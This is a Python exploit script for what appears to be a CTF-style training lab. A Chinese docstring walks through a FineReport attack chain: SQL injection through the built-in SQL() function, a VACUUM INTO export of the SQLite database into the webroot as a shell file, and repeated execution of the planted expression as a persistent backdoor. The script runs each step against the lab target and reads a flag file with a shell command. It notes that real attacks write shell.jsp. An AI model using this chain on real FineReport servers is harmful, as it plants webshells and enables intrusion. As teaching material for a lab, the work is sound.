"""L4 · 完整帆软链：SQL 注入 -> VACUUM INTO 写 shell -> 持久化执行

这一关还原真实帆软漏洞里最有代表性的一条链：

    1) 表达式里调内置 SQL() 函数，往 FRDemo 这张 SQLite 库里 INSERT/UPDATE
       一行内容，内容是带恶意表达式的"模板片段"
    2) 用 SQLite 的 VACUUM INTO 把整个数据库导出到 webroot/shell.cpt
       —— 真实攻击里目标路径是 webroot/shell.jsp
    3) 访问 /webroot/shell.cpt，容器把落地文件里的表达式再求值一次
       —— 等价于 JSP 容器执行 webshell

为什么这一步比 L2 危害更大？因为 L2 是一次性注入，请求结束就没了；
而 L4 在磁盘上留下了一个可反复触发的后门，参数过滤根本管不到它。

跑法：python3 05_sql_chain.py
"""

import sys

from _util import VULN, cell, find_flag, get, js_exec, sql

SHELL_URL = VULN + "/webroot/shell.cpt"


def main():
    print("L4 · SQL 函数 + VACUUM INTO 写 shell\n")

    # 恶意表达式读 flag_l4；里面没有单引号，能直接塞进 SQL 单引号字符串
    expr = js_exec("cat /flag_l4")
    content = "<!--FR_SHELL_START-->%s<!--FR_SHELL_END-->" % expr

    print("  [1/3] 往 FRDemo.t_shell 写入恶意模板片段")
    r1 = sql("UPDATE t_shell SET content='%s'" % content)
    print("        SQL() 返回: %s" % cell(r1.get("rendered", "")))

    print("  [2/3] VACUUM INTO 导出到 webroot/shell.cpt")
    r2 = sql("VACUUM INTO '/app/webroot/shell.cpt'")
    out2 = cell(r2.get("rendered", ""))
    print("        SQL() 返回: %s" % out2)
    if "ERR" in out2:
        print("[-] 导出失败，检查 sqlite-jdbc 版本是否 >= 3.27", file=sys.stderr)
        return 1

    print("  [3/3] 访问落地 shell: %s" % SHELL_URL)
    status, body = get(SHELL_URL)
    print("        HTTP %s: %s" % (status, body.strip()))

    flag = find_flag(body)
    if not flag:
        print("[-] 没在 shell 回显里找到 flag。", file=sys.stderr)
        return 1

    print("\n[+] L4 flag: %s" % flag)
    print("    落地文件在 finereport-ssti/app/webroot/shell.cpt，可以用编辑器打开看。")
    print("    再访问一次上面的 URL，flag 仍然在 —— 这就是持久化的含义。\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
